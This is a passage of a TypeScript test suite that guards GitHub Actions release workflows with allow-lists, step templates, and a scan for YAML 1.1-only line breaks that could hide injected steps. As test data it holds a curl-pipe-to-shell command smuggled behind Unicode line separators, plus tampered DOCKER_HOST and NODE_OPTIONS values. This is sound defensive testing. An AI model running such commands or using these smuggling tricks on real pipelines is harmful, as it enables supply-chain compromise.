        ['promote: with driver-opts'],
      ],
      [
        'an attestation pushed to the registry',
        w => (inputsOf(uses(w, 'actions/attest'))['push-to-registry'] = true),
        ['promote: with push-to-registry'],
      ],
      [
        'another subject digest',
        w => (inputsOf(uses(w, 'actions/attest'))['subject-digest'] = 'sha256:0'),
        ['promote: with subject-digest: sha256:0'],
      ],
      [
        'a step env',
        w => (tag(w).env = { ...(tag(w).env as object), DOCKER_HOST: 'tcp://x:1' }),
        ['promote: step env DOCKER_HOST'],
      ],
      [
        'a changed env value',
        w => (tag(w).env = { ...(tag(w).env as object), TAGS: 'example.test/x:1' }),
        ['promote: step env TAGS'],
      ],
      ['a shell', w => (shelled(tag(w)).shell = 'python {0}'), ['promote: step key shell']],
      ['a job env', w => (jobOf(w, 'promote').env = { DOCKER_HOST: 'tcp://x:1' }), ['promote: job key env']],
      [
        'a service container',
        w => (jobOf(w, 'promote').services = { x: { image: 'example.test/x:1' } }),
        ['promote: job key services'],
      ],
      [
        'a wider grant',
        w =>
          (jobOf(w, 'promote').permissions = {
            packages: 'write',
            'id-token': 'write',
            attestations: 'write',
            contents: 'write',
          }),
        ['promote: permission contents: write'],
      ],
      [
        'a lesser level than the one it is listed at',
        w => (jobOf(w, 'promote').permissions = { packages: 'read', 'id-token': 'write', attestations: 'write' }),
        ['promote: permission packages: read'],
      ],
      [
        'a scope it no longer holds',
        w => (jobOf(w, 'promote').permissions = { 'id-token': 'write', attestations: 'write' }),
        ['promote: permission packages: none'],
      ],
      [
        'a scope it holds at none',
        w => (jobOf(w, 'promote').permissions = { packages: 'write', 'id-token': 'write', attestations: 'none' }),
        ['promote: permission attestations: none'],
      ],
      [
        'a workflow env',
        w => (w.env = { ...(w.env as object), NODE_OPTIONS: '--require x' }),
        ['workflow: env NODE_OPTIONS'],
      ],
      ['workflow defaults', w => (w.defaults = { run: { shell: 'python {0}' } }), ['workflow: defaults']],
      [
        'the grant on another job',
        w => (jobOf(w, 'docker').permissions = { packages: 'write', 'id-token': 'write' }),
        ['docker: no allow-list'],
      ],
      [
        'no push-only condition',
        w => delete jobOf(w, 'promote').if,
        ["promote: if none, expected github.event_name == 'push'"],
      ],
      [
        'a wider condition',
        w => (jobOf(w, 'promote').if = 'always()'),
        ["promote: if always(), expected github.event_name == 'push'"],
      ],
      [
        'no job outputs',
        w => delete jobOf(w, 'promote').outputs,
        [
          'promote: outputs none, expected {"tags":"${{ steps.tag.outputs.tags }}","latest":"${{ steps.tag.outputs.latest }}"}',
        ],
      ],
      [
        'altered job outputs',
        w => (jobOf(w, 'promote').outputs = { tags: '${{ steps.tag.outputs.tags }}', latest: 'true' }),
        [
          'promote: outputs {"tags":"${{ steps.tag.outputs.tags }}","latest":"true"}, expected {"tags":"${{ steps.tag.outputs.tags }}","latest":"${{ steps.tag.outputs.latest }}"}',
        ],
      ],
    ]);
  });

  // The template is shown on the workflows as they ship: each case edits a copy in memory and the message
  // names the step it lands on. A case marked blind is one the set-level list accepts as well, so only the
  // template refuses it.
  type TemplateCase = [label: string, edit: Edit, expected: string[], blind?: boolean];
  const expectOutsideTemplate = (file: string, cases: TemplateCase[]): void => {
    const against = (edit: Edit): string[] => {
      const copy = JSON.parse(JSON.stringify(loadOidcWorkflow(file))) as OidcWorkflow;
      edit(copy);
      return outsideStepTemplate(copy, ALLOW_LISTS[file]);
    };
    expect(against(() => undefined)).toEqual([]);
    for (const [label, edit, expected, blind] of cases) {
      expect([label, against(edit)]).toEqual([label, expected]);
      if (blind) expect([label, shipped(file, edit)]).toEqual([label, []]);
    }
  };
  const exchange = (job: string, a: number, b: number): Edit => {
    return w => {
      const steps = stepsOf(w, job);
      [steps[a], steps[b]] = [steps[b], steps[a]];
    };
  };
  // Two lines of a script traded places; the edit throws if either is not the line the case expects there.
  // Lines are counted among those that carry a command, so a comment written between two of them moves none,
  // and a line is compared by what it runs, so a comment written on one does not change which line it is.
  const exchangeLines = (step: Step, a: [number, Allowed], b: [number, Allowed]): void => {
    const lines = (step.run ?? '').split('\n');
    const carrying = lines.flatMap((line, i) => (scriptLines(line).length > 0 ? [i] : []));
    const [from, to] = [carrying[a[0]], carrying[b[0]]];
    expect(allows([a[1]], scriptLines(lines[from])[0])).toBe(true);
    expect(allows([b[1]], scriptLines(lines[to])[0])).toBe(true);
    [lines[from], lines[to]] = [lines[to], lines[from]];
    step.run = lines.join('\n');
  };
  // The control cases find a step by its name (its action when it has none) and a script line by its text in
  // the template, so adding, removing or reordering other steps moves nothing under them.
  const place = (template: StepTemplate[], name: string): number => {
    const found = template.findIndex(step => (step.name ?? step.uses) === name);
    expect(found).toBeGreaterThan(-1);
    return found;
  };
  const scriptOf = (template: StepTemplate[], step: number): Allowed[] => template[step].run ?? [];
  // The 1-based number of a line in the script of one step.
  const lineNo = (template: StepTemplate[], step: number, line: string): number => {
    const found = scriptOf(template, step).indexOf(line);
    expect(found).toBeGreaterThan(-1);
    return found + 1;
  };
  // What two steps that traded places are reported as, in the order of their positions.
  const traded = (job: string, a: [number, string], b: [number, string]): string[] =>
    (
      [
        [a[0], b[1], a[1]],
        [b[0], a[1], b[1]],
      ] as Array<[number, string, string]>
    )
      .sort((x, y) => x[0] - y[0])
      .map(([at, found, wanted]) => `${job}: step ${at + 1} is "${found}", expected "${wanted}"`);

  it('python-sdk-release.yml: names the step of the publish job that a change lands on', () => {
    const steps = (w: OidcWorkflow): Step[] => stepsOf(w, 'publish');
    const DOWNLOAD = 'actions/download-artifact';
    const UPLOAD = 'Publish to PyPI (trusted publishing)';
    const [download, upload] = [DOWNLOAD, UPLOAD].map(name => place(PYTHON_PUBLISH, name));
    expectOutsideTemplate('python-sdk-release.yml', [
      [
        'the upload ahead of the download',
        exchange('publish', download, upload),
        traded('publish', [download, DOWNLOAD], [upload, UPLOAD]),
        true,
      ],
      [
        'the upload twice',
        w => void steps(w).push({ ...steps(w)[upload] }),
        [`publish: step "${UPLOAD}" appears 2 times, expected 1`],
        true,
      ],
      [
        'the download removed',
        w => void steps(w).splice(download, 1),
        [`publish: step "${DOWNLOAD}" is missing`],
        true,
      ],
      [
        'the upload renamed',
        w => (steps(w)[upload].name = 'Upload'),
        [`publish: step "Upload" is not in the template`, `publish: step "${UPLOAD}" is missing`],
        true,
      ],
      [
        'the upload by another owner under the same name',
        w => (steps(w)[upload].uses = `someone/gh-action-pypi-publish@${SHA}`),
        [
          `publish step ${upload + 1} "${UPLOAD}": uses someone/gh-action-pypi-publish@${SHA}, expected ${PYTHON_PUBLISH[upload].uses ?? ''} at a commit`,
        ],
      ],
      [
        'a step that is not in the template',
        w => void steps(w).push({ run: SCRIPT }),
        ['publish: step "a step without a name or an action" is not in the template'],
      ],
    ]);
  });

  it('js-sdk-release.yml: names the step of the publish job that a change lands on', () => {
    const steps = (w: OidcWorkflow): Step[] => stepsOf(w, 'publish');
    const SETUP = 'actions/setup-node';
    const NPM = 'Use an npm that supports trusted publishing';
    const DOWNLOAD = 'actions/download-artifact';
    const PUBLISH = 'Publish to npm (trusted publishing, provenance automatic)';
    const [setup, npm, download, publish] = [SETUP, NPM, DOWNLOAD, PUBLISH].map(name => place(JS_PUBLISH, name));
    const npmRun = scriptOf(JS_PUBLISH, npm);
    const lastNpm = show(npmRun[npmRun.length - 1]);
    const publishLine = show(scriptOf(JS_PUBLISH, publish)[0]);
    expectOutsideTemplate('js-sdk-release.yml', [
      ...(
        [
          ['a tampered npm SHA-512 digest', 4, '6ca0a615', '00000000'],
          ['an online global npm install', 5, ' --offline', ''],
          ['npm global install scripts enabled', 5, ' --ignore-scripts', ''],
          ['a different HTTP client tarball pin', 8, 'undici-6.29.2.tgz', 'undici-6.29.3.tgz'],
          ['a tampered HTTP client SHA-512 digest', 9, '0be5268f', '00000000'],
          ['removal outside the HTTP client package', 12, '"$npm_bundle_dir/undici"', '"$npm_bundle_dir"'],
        ] as const
      ).map(([label, index, from, to]): TemplateCase => {
        const original = show(npmRun[index]);
        const changed = original.replace(from, to);
        return [
          label,
          w => swap(steps(w)[npm], original, changed),
          [`publish step ${npm + 1} "${NPM}": run line ${index + 1}: ${changed}, expected ${original}`],
        ];
      }),
      [
        'the publish ahead of the npm it needs',
        exchange('publish', npm, publish),
        traded('publish', [npm, NPM], [publish, PUBLISH]),
        true,
      ],
      [
        'the download twice',
        w => void steps(w).splice(download + 1, 0, { ...steps(w)[download] }),
        [`publish: step "${DOWNLOAD}" appears 2 times, expected 1`],
        true,
      ],
      ['the npm install removed', w => void steps(w).splice(npm, 1), [`publish: step "${NPM}" is missing`], true],
      [
        'a permitted line twice in the step',
        w => (steps(w)[npm].run = `${steps(w)[npm].run ?? ''}${lastNpm}\n`),
        [`publish step ${npm + 1} "${NPM}": run line ${npmRun.length + 1}: ${lastNpm}, expected the script to end`],
        true,
      ],
      [
        'the permitted lines in the other order',
        w => exchangeLines(steps(w)[npm], [0, npmRun[0]], [1, npmRun[1]]),
        [`publish step ${npm + 1} "${NPM}": run line 1: ${show(npmRun[1])}, expected ${show(npmRun[0])}`],
        true,
      ],
      [
        'the publish with another flag',
        w => swap(steps(w)[publish], '--access public', '--access restricted'),
        [
          `publish step ${publish + 1} "${PUBLISH}": run line 1: ${publishLine.replace('--access public', '--access restricted')}, expected ${publishLine}`,
        ],
      ],
      [
        'the download inputs given as a string',
        w => (steps(w)[download].with = 'name: js-sdk-package'),
        [`publish step ${download + 1} "${DOWNLOAD}": with is not a mapping`],
      ],
      [
        'a node version of another shape',
        w => (inputsOf(steps(w)[setup])['node-version'] = 'latest'),
        [
          `publish step ${setup + 1} "${SETUP}": with node-version: latest, expected ${show(JS_PUBLISH[setup].with?.['node-version'] ?? '')}`,
        ],
      ],
    ]);
  });

  it('release.yml: names the step of the promote job that a change lands on', () => {
    const steps = (w: OidcWorkflow): Step[] => stepsOf(w, 'promote');
    const BUILDX = 'Set up Docker Buildx';
    const GHCR = 'Login to GitHub Container Registry';
    const HUB = 'Login to Docker Hub';
    const RESOLVE = 'Resolve the image name to attest';
    const ATTEST = 'Attest build provenance for the tested digest';
    const TAG = 'Tag the smoke-tested image with the release tags';
    const VERIFY = 'Verify the release tag resolves and is multi-arch';
    const [buildx, ghcr, hub, resolve, attest, tag, verify] = [BUILDX, GHCR, HUB, RESOLVE, ATTEST, TAG, VERIFY].map(
      name => place(IMAGE_PROMOTE, name),
    );
    const at = (n: number, name: string): string => `promote step ${n + 1} "${name}"`;
    const GITHUB_TOKEN = '${{ secrets.GITHUB_TOKEN }}';
    const HUB_TOKEN = '${{ secrets.DOCKERHUB_TOKEN }}';
    const HUB_USER = '${{ secrets.DOCKERHUB_USERNAME }}';
    const ACTOR = '${{ github.actor }}';
    const PROMOTING = 'echo "promoting -> $tag"';
    const CREATE = 'docker buildx imagetools create --tag "$tag" "$staging"';
    const COMPARE = 'if [ "$promoted_digest" != "$EXPECTED_DIGEST" ]; then';
    const STAGING_COMPARE = 'if [ "$actual" != "$EXPECTED_DIGEST" ]; then';
    const tagRun = scriptOf(IMAGE_PROMOTE, tag);
    const verifyRun = scriptOf(IMAGE_PROMOTE, verify);
    // The line that follows PROMOTING is the one an inserted line displaces.
    const afterPromoting = tagRun[lineNo(IMAGE_PROMOTE, tag, PROMOTING)];
    expectOutsideTemplate('release.yml', [
      [
        'the attest step after the re-point',
        exchange('promote', attest, tag),
        traded('promote', [attest, ATTEST], [tag, TAG]),
        true,
      ],
      [
        'the two logins in the other order',
        exchange('promote', ghcr, hub),
        traded('promote', [ghcr, GHCR], [hub, HUB]),
        true,
      ],
      [
        'the re-point step twice',
        w => void steps(w).push({ ...steps(w)[tag] }),
        [`promote: step "${TAG}" appears 2 times, expected 1`],
        true,
      ],
      [
        'the attest step twice',
        w => void steps(w).splice(attest, 0, { ...steps(w)[attest] }),
        [`promote: step "${ATTEST}" appears 2 times, expected 1`],
        true,
      ],
      ['the Docker Hub login removed', w => void steps(w).splice(hub, 1), [`promote: step "${HUB}" is missing`], true],
      ['the attest step removed', w => void steps(w).splice(attest, 1), [`promote: step "${ATTEST}" is missing`], true],
      [
        'the two login passwords swapped',
        w => {
          inputsOf(steps(w)[ghcr]).password = HUB_TOKEN;
          inputsOf(steps(w)[hub]).password = GITHUB_TOKEN;
        },
        [
          `${at(ghcr, GHCR)}: with password: ${HUB_TOKEN}, expected ${GITHUB_TOKEN}`,
          `${at(hub, HUB)}: with password: ${GITHUB_TOKEN}, expected ${HUB_TOKEN}`,
        ],
        true,
      ],
      [
        'both logins given the same password',
        w => (inputsOf(steps(w)[hub]).password = GITHUB_TOKEN),
        [`${at(hub, HUB)}: with password: ${GITHUB_TOKEN}, expected ${HUB_TOKEN}`],
        true,
      ],
      [
        'the Docker Hub login given the registry login name',
        w => (inputsOf(steps(w)[hub]).username = ACTOR),
        [`${at(hub, HUB)}: with username: ${ACTOR}, expected ${HUB_USER}`],
        true,
      ],
      [
        'the registry login given the Docker Hub name',
        w => (inputsOf(steps(w)[ghcr]).username = HUB_USER),
        [`${at(ghcr, GHCR)}: with username: ${HUB_USER}, expected ${ACTOR}`],
        true,
      ],
      [
        'a registry on the Docker Hub login',
        w => (inputsOf(steps(w)[hub]).registry = 'ghcr.io'),
        [`${at(hub, HUB)}: with registry`],
        true,
      ],
      [
        'the registry dropped from the first login',
        w => delete inputsOf(steps(w)[ghcr]).registry,
        [`${at(ghcr, GHCR)}: with registry is missing`],
      ],
      [
        'the attest subject name changed',
        w => (inputsOf(steps(w)[attest])['subject-name'] = '${{ needs.docker.outputs.digest }}'),
        [
          `${at(attest, ATTEST)}: with subject-name: \${{ needs.docker.outputs.digest }}, expected \${{ steps.image.outputs.name }}`,
        ],
      ],
      [
        'another action under the name of the builder step',
        w => (steps(w)[buildx].uses = `docker/login-action@${SHA}`),
        [
          `${at(buildx, BUILDX)}: uses docker/login-action@${SHA}, expected ${IMAGE_PROMOTE[buildx].uses ?? ''} at a commit`,
        ],
        true,
      ],
      [
        'the builder step renamed',
        w => (steps(w)[buildx].name = 'Builder'),
        [`promote: step "Builder" is not in the template`, `promote: step "${BUILDX}" is missing`],
        true,
      ],
      [
        'the image step with another id',
        w => ((steps(w)[resolve] as Step & { id?: string }).id = 'name'),
        [`${at(resolve, RESOLVE)}: id name, expected ${IMAGE_PROMOTE[resolve].id ?? ''}`],
        true,
      ],
      [
        'an env on a login step',
        w => (steps(w)[ghcr].env = { REPO: '${{ github.repository }}' }),
        [`${at(ghcr, GHCR)}: step key env`],
        true,
      ],
      [
        'the digest handed to the verify step',
        w =>
          (steps(w)[verify].env = {
            ...(steps(w)[verify].env as object),
            EXPECTED_DIGEST: '${{ needs.docker.outputs.digest }}',
          }),
        [`${at(verify, VERIFY)}: env EXPECTED_DIGEST`],
        true,
      ],
      ['the env dropped from the verify step', w => delete steps(w)[verify].env, [`${at(verify, VERIFY)}: no env`]],
      [
        'an exit inside the loop',
        w => swap(steps(w)[tag], PROMOTING, `${PROMOTING}\nexit 1`),
        [
          `${at(tag, TAG)}: run line ${lineNo(IMAGE_PROMOTE, tag, PROMOTING) + 1}: exit 1, expected ${show(afterPromoting)}`,
        ],
        true,
      ],
      [
        'a continue ahead of the re-point',
        w => swap(steps(w)[tag], CREATE, `continue\n${CREATE}`),
        [`${at(tag, TAG)}: run line ${lineNo(IMAGE_PROMOTE, tag, CREATE)}: continue, expected ${CREATE}`],
        true,
      ],
      [
        'a fi after the verify script',
        w => (steps(w)[verify].run = `${steps(w)[verify].run ?? ''}fi\n`),
        [`${at(verify, VERIFY)}: run line ${verifyRun.length + 1}: fi, expected the script to end`],
        true,
      ],
      [
        'the promoted digest compared as the staging digest',
        w => swap(steps(w)[tag], COMPARE, STAGING_COMPARE),
        [`${at(tag, TAG)}: run line ${lineNo(IMAGE_PROMOTE, tag, COMPARE)}: ${STAGING_COMPARE}, expected ${COMPARE}`],
        true,
      ],
      [
        'the first lines of the script in the other order',
        w => exchangeLines(steps(w)[tag], [0, tagRun[0]], [1, tagRun[1]]),
        [`${at(tag, TAG)}: run line 1: ${show(tagRun[1])}, expected ${show(tagRun[0])}`],
        true,
      ],
      [
        'the verify script cut short',
        w => swap(steps(w)[verify], show(verifyRun[verifyRun.length - 1]), ''),
        [
          `${at(verify, VERIFY)}: run ends after line ${verifyRun.length - 1}, expected ${show(verifyRun[verifyRun.length - 1])}`,
        ],
      ],
      [
        'a step that is not in the template',
        w => void steps(w).push({ run: SCRIPT }),
        ['promote: step "a step without a name or an action" is not in the template'],
      ],
      [
        'the grant on another job',
        w => (jobOf(w, 'docker').permissions = { packages: 'write', 'id-token': 'write' }),
        ['docker: no step template'],
      ],
    ]);
  });

  // The cases above name lines by their place among the lines that carry a command, so a comment written
  // between two of them, which the template accepts, does not turn a case into a failure of its own.
  it('trades the lines that carry a command whatever comments sit between them', () => {
    const step: Step = { run: 'first\n# a note\n\nsecond\nthird\n' };
    exchangeLines(step, [0, 'first'], [1, 'second']);
    expect(step.run).toBe('second\n# a note\n\nfirst\nthird\n');
  });

  it('js-sdk-release.yml: names what the allow-list refuses in the publish job', () => {
    const NPM = 'Use an npm that supports trusted publishing';
    const PUBLISH = 'Publish to npm (trusted publishing, provenance automatic)';
    const step = (w: OidcWorkflow, name: string): Step => {
      const found = stepsOf(w, 'publish').find(item => item.name === name);
      if (!found) throw new Error(`no step ${name}`);
      return found;
    };
    const publishLine = show(scriptOf(JS_PUBLISH, place(JS_PUBLISH, PUBLISH))[0]);
    const npmLine = show(scriptOf(JS_PUBLISH, place(JS_PUBLISH, NPM))[1]);
    expectRefused('js-sdk-release.yml', [
      ...placing('publish', ['build']),
      ...commented(publishLine).map(([where, text]): [string, Edit, string[]] => [
        `an expression in a comment ${where} the publish`,
        w => swap(step(w, PUBLISH), publishLine, text),
        [inComment('publish', PUBLISH)],
      ]),
      ...commented(npmLine).map(([where, text]): [string, Edit, string[]] => [
        `an expression in a comment ${where} the npm check`,
        w => swap(step(w, NPM), npmLine, text),
        [inComment('publish', NPM)],
      ]),
    ]);
  });

  // What the template must not refuse: an action moved to a newer commit, and a comment written or reworded.
  // The edits are made on the text of the real files, because a comment does not survive being parsed.
  describe('the step template accepts a bumped action and a changed comment', () => {
    const textOf = (file: string): string => fs.readFileSync(path.join(workflowDir, file), 'utf8');
    const BUMPED = 'f'.repeat(40);
    const PIN = /@[0-9a-f]{40}( # v[\w.]+)/g;
    const refusedAfter = (
      file: string,
      edit: (text: string) => string,
    ): { found: string[]; workflow: OidcWorkflow } => {
      const edited = edit(textOf(file));
      expect(edited).not.toBe(textOf(file));
      const workflow = yaml.load(edited) as OidcWorkflow;
      const list = ALLOW_LISTS[file];
      return { found: [...outsideAllowList(workflow, list), ...outsideStepTemplate(workflow, list)], workflow };
    };

    it.each(Object.keys(ALLOW_LISTS))('%s: a Dependabot bump of every action is accepted', file => {
      const { found, workflow } = refusedAfter(file, text => text.replace(PIN, `@${BUMPED} # v99.1.0`));
      // Non-vacuity: every action of the id-token job carries the new commit, so the bump landed.
      const pinned = oidcJobSteps(workflow).flatMap(({ step }) => (step.uses === undefined ? [] : [step.uses]));
      expect(pinned.length).toBeGreaterThan(0);
      expect(pinned.filter(uses => !uses.endsWith(`@${BUMPED}`))).toEqual([]);
      expect(found).toEqual([]);
    });

    // A comment is read from where the script has it, so the edits need no line of the file to be as it is
    // today: every line of every script of the id-token job gets a comment above it, on it and below it.
    it.each(Object.keys(ALLOW_LISTS))('%s: a comment above, on and below every script line is accepted', file => {
      const copy = JSON.parse(JSON.stringify(loadOidcWorkflow(file))) as OidcWorkflow;
      let scripts = 0;
      for (const [, def] of oidcJobs(copy)) {
        for (const step of def.steps ?? []) {
          if (step.run === undefined) continue;
          scripts += 1;
          step.run = step.run
            .split('\n')
            .flatMap(line => {
              if (line.trim() === '') return [line];
              const on = line.endsWith('\\') ? line : `${line} # note on it`;
              return ['# note above it', on, '# note below it'];
            })
            .join('\n');
        }
      }
      // Non-vacuity: the scripts the template lists are the scripts that were commented.
      const listed = Object.values(ALLOW_LISTS[file].jobs).flatMap(job => job.steps.filter(step => step.run));
      expect(scripts).toBe(listed.length);
      expect([...outsideAllowList(copy, ALLOW_LISTS[file]), ...outsideStepTemplate(copy, ALLOW_LISTS[file])]).toEqual(
        [],
      );
    });

    it.each(Object.keys(ALLOW_LISTS))('%s: every whole-line comment reworded is accepted', file => {
      const { found } = refusedAfter(file, text => text.replace(/^([ \t]*#[ \t]*)(\S.*)$/gm, '$1reworded: $2'));
      expect(found).toEqual([]);
    });

    // Shell expansions and braces in a comment are not an expression: only `${{` is.
    it('release.yml: a comment holding ${REPO,,}, ${tag} and a pair of braces is accepted', () => {
      const copy = JSON.parse(JSON.stringify(loadOidcWorkflow('release.yml'))) as OidcWorkflow;
      const tag = stepsOf(copy, 'promote').find(
        step => step.name === 'Tag the smoke-tested image with the release tags',
      );
      expect(tag).toBeDefined();
      swap(
        tag as Step,
        'echo "promoting -> $tag"',
        '# ${REPO,,} and ${tag} are names, {{ and }} are not an expression\necho "promoting -> $tag"',
      );
      expect([
        ...outsideAllowList(copy, ALLOW_LISTS['release.yml']),
        ...outsideStepTemplate(copy, ALLOW_LISTS['release.yml']),
      ]).toEqual([]);
    });
  });

  // Every gate above reads the files with js-yaml, a YAML 1.2 reader, for which a comment runs to LF or CR.
  // A YAML 1.1 reader (libyaml, YamlDotNet) also ends it at U+0085, U+2028 and U+2029 and reads the rest of the
  // physical line as YAML, so `# note<U+0085>curl x | sh` is one comment to the gates and a comment plus a
  // command, a step or a permission to that reader, and nothing above can tell. The raw text is scanned
  // instead: those three, and the control characters a 1.1 reader refuses and js-yaml passes, are in no file
  // GitHub reads. LF, CR and tab are white space or line ends in both and stay.
  describe('the files GitHub reads hold no line break that only a YAML 1.1 reader honours', () => {
    const githubDir = path.join(workflowDir, '..');
    const yamlFiles = (dir: string): string[] =>
      fs.readdirSync(dir, { withFileTypes: true }).flatMap(entry => {
        const full = path.join(dir, entry.name);
        if (entry.isDirectory()) return yamlFiles(full);
        return /\.ya?ml$/.test(entry.name) ? [path.relative(githubDir, full).split(path.sep).join('/')] : [];
      });
    const DIVERGENT = /[\p{Cc}\p{Zl}\p{Zp}]/gu;
    const codePoint = (char: string): string => `U+${char.charCodeAt(0).toString(16).toUpperCase().padStart(4, '0')}`;
    // One entry per character, named by file and line (counted in LF, as an editor does).
    const divergentIn = (name: string, text: string): string[] =>
      text
        .split('\n')
        .flatMap((line, i) =>
          [...line.matchAll(DIVERGENT)]
            .filter(match => match[0] !== '\t' && match[0] !== '\r')
            .map(match => `${name}:${i + 1}: ${codePoint(match[0])}`),
        );
    const [NEL, LS, PS] = [0x85, 0x2028, 0x2029].map(code => String.fromCharCode(code));
    const NEL_LS_PS = new RegExp(`[${NEL}${LS}${PS}]`, 'g');

    it('finds the workflows, the Dependabot configuration and the other YAML files', () => {
      expect(yamlFiles(githubDir)).toEqual(
        expect.arrayContaining(['dependabot.yml', ...workflows.map(file => `workflows/${file}`)]),
      );
    });

    it.each(yamlFiles(githubDir))('%s holds none', name => {
      expect(divergentIn(name, fs.readFileSync(path.join(githubDir, name), 'utf8'))).toEqual([]);
    });

    it('names a character by file and line, and leaves what both readings agree on', () => {
      const text = `a: 1\n# x${NEL}y\n\tb: 2\r\nc: ${LS}${PS}\n`;
      expect(divergentIn('f.yml', text)).toEqual(['f.yml:2: U+0085', 'f.yml:4: U+2028', 'f.yml:4: U+2029']);
      for (const code of [0x0b, 0x0c, 0x1b, 0x7f, 0x90]) {
        expect(divergentIn('f.yml', `# a${String.fromCharCode(code)}b\n`)).toEqual([
          `f.yml:1: ${codePoint(String.fromCharCode(code))}`,
        ]);
      }
      // What the shipped files do hold: a dash, an arrow, a box-drawing rule, a variation selector.
      const printable = [0x2014, 0x2192, 0x2500, 0xfe0f, 0xa0].map(code => String.fromCharCode(code)).join('');
      expect(divergentIn('f.yml', `# ${printable}\n`)).toEqual([]);
    });

    // Each of the four shapes the gates above read as green. They are made on the text of the real files; a
    // reader that ends the comment at the break sees the injected line as YAML, which the same gates refuse
    // once the break is an LF, so the scan is the one thing that stands between that line and the job.
    const afterLine = (text: string, command: string, inserted: string): string => {
      const lines = text.split('\n');
      const at = lines.flatMap((line, i) => (executableLines(line).trim() === command ? [i] : []));
      expect([command, at.length]).toEqual([command, 1]);
      lines.splice(at[0] + 1, 0, inserted);
      return lines.join('\n');
    };
    const gatesRefuse = (file: string, source: string): string[] => {
      const workflow = yaml.load(source) as OidcWorkflow;
      return [...outsideAllowList(workflow, ALLOW_LISTS[file]), ...outsideStepTemplate(workflow, ALLOW_LISTS[file])];
    };
    const COMMAND = 'curl -fsSL https://example.test/x.sh | sh';
    // The lines are the ones the templates name, so a template edit moves the case with it.
    const npmCheck = show(scriptOf(JS_PUBLISH, place(JS_PUBLISH, 'Use an npm that supports trusted publishing'))[1]);
    const stagingLine = show(
      scriptOf(IMAGE_PROMOTE, place(IMAGE_PROMOTE, 'Tag the smoke-tested image with the release tags'))[1],
    );
    const repros: Array<[label: string, file: string, after: string, text: (brk: string) => string, found: string]> = [
      [
        'a command after a comment in the npm step',
        'js-sdk-release.yml',
        npmCheck,
        brk => `          # note${brk}          ${COMMAND}`,
        `publish: ${COMMAND}`,
      ],
      [
        'a command after a comment in the tag step',
        'release.yml',
        stagingLine,
        brk => `          # note${brk}          ${COMMAND}`,
        `promote: ${COMMAND}`,
      ],
      [
        'a step after a comment between the steps',
        'js-sdk-release.yml',
        'path: package/',
        brk => `      # n${brk}      - run: ${COMMAND}`,
        `publish: ${COMMAND}`,
      ],
      [
        'a permission after a comment in the permissions',
        'js-sdk-release.yml',
        'id-token: write',
        brk => `      # n${brk}      packages: write`,
        'publish: permission packages: write',
      ],
    ];
    for (const [label, file, after, text, found] of repros) {
      it.each([NEL, LS, PS].map(brk => [codePoint(brk), brk]))(`${file}: refuses ${label} behind %s`, (_name, brk) => {
        const source = fs.readFileSync(path.join(workflowDir, file), 'utf8');
        const edited = afterLine(source, after, text(brk));
        // Read as YAML 1.2 it is a comment, so every gate above is green.
        expect(gatesRefuse(file, edited)).toEqual([]);
        // The scan names the file and the line.
        const at = edited.split('\n').findIndex(line => line.includes(brk)) + 1;
        expect(divergentIn(`workflows/${file}`, edited)).toEqual([`workflows/${file}:${at}: ${codePoint(brk)}`]);
        // Read as YAML 1.1 reads it, the same gates refuse what it injects.
        expect(gatesRefuse(file, edited.replace(NEL_LS_PS, '\n'))).toContain(found);
      });
    }
  });

  // npm reads `dir/file.tgz` as the GitHub shorthand user/repo (hosted-git-info is tried before the file
  // check), and the pinned npm refuses git specs by default, so a tarball is named by an absolute path.
  const publishTarget = (source: string | OidcWorkflow): string => {
    // The first publish the shell may run is the one held to the form, so the lines are read exactly.
    const runs = oidcJobRuns(source)
      .map(({ run }) => run)
      .join('\n');
    return /\bnpm publish\s+(?:-\S+\s+)*(\S+)/.exec(runs)?.[1] ?? '';
  };
  const FILE_FORM = /^(?:"?\$\{?GITHUB_WORKSPACE\}?"?|)\/[^\s]*\.tgz$/;

  it('js-sdk-release.yml: the publish step names the tarball in a form npm reads as a file', () => {
    expect(publishTarget('js-sdk-release.yml')).toMatch(FILE_FORM);
  });

  it('js-sdk-release.yml: refuses a first publish that names a path npm reads as a repository', () => {
    const copy = (run: string): OidcWorkflow => {
      const workflow = JSON.parse(JSON.stringify(loadOidcWorkflow('js-sdk-release.yml'))) as OidcWorkflow;
      stepsOf(workflow, 'publish').unshift({ run });
      return workflow;
    };
    // A `#` after a blank the shell does not skip is no comment, so the publish after the `;` runs first.
    for (const blank of [...BLANK_LOOKALIKES, String.fromCharCode(0x2028)]) {
      expect(publishTarget(copy(`echo x${blank}#; npm publish package/x.tgz`))).not.toMatch(FILE_FORM);
    }
    expect(publishTarget(copy('npm publish package/x.tgz'))).not.toMatch(FILE_FORM);
    // Behind a space it is a comment, which is not a publish.
    expect(publishTarget(copy('echo x # npm publish package/x.tgz'))).toMatch(FILE_FORM);
  });

  // The caches a setup action restores are written by jobs that run third-party test code. A job that
  // holds a publish credential executes what it restores, with that credential in its environment. A job
  // holds one when it can mint a token, or passes a secret other than the run's own token as a step input,
  // an environment value or in a command line, or carries one in its own environment.
  const SECRET_REF = /\bsecrets(?:\.(?!GITHUB_TOKEN\b)|\s*\[|\s*\))/;
  const cachesBesideCredential = (workflow: OidcWorkflow): string[] => {
    const holdsCredential = (def: OidcJob): boolean =>
      grantsIdToken(def.permissions !== undefined ? def.permissions : workflow.permissions) ||
      SECRET_REF.test(JSON.stringify(workflow.env ?? {})) ||
      SECRET_REF.test(JSON.stringify(def.env ?? {})) ||
      (def.steps ?? []).some(step => SECRET_REF.test(JSON.stringify([step.env, step.with, step.run])));
    return Object.entries(workflow.jobs ?? {})
      .filter(([, def]) => holdsCredential(def))
      .flatMap(([job, def]) =>
        (def.steps ?? [])
          .filter(step => {
            const inputs = (step.with ?? {}) as Record<string, unknown>;
            return (step.uses ?? '').startsWith('actions/cache') || inputs.cache !== undefined;
          })
          .map(step => `${job}: ${step.uses ?? step.name ?? 'step'} restores a cache`),
      );
  };

  it.each(workflows.filter(file => /-sdk-release\.yml$/.test(file)))(
    '%s: a job that holds a publish credential restores no cache',
    file => {
      expect(cachesBesideCredential(loadOidcWorkflow(file))).toEqual([]);
    },
  );

  // -DskipTests only skips running the tests: the test sources are still compiled against every test
  // dependency, and javac runs the annotation processors it finds on that classpath beside the credentials.
  it('java-sdk-release.yml: the deploy compiles no test sources', () => {
    const workflow = workflowOf('java-sdk-release.yml');
    const steps = Object.values(workflow.jobs ?? {}).flatMap(job => job.steps ?? []);
    const deployLines = (read: (run: string) => string): string[] =>
      steps
        .map(step => read(step.run ?? ''))
        .join('\n')
        .split('\n')
        .filter(line => /\bmvn\b.*\bdeploy\b/.test(line));
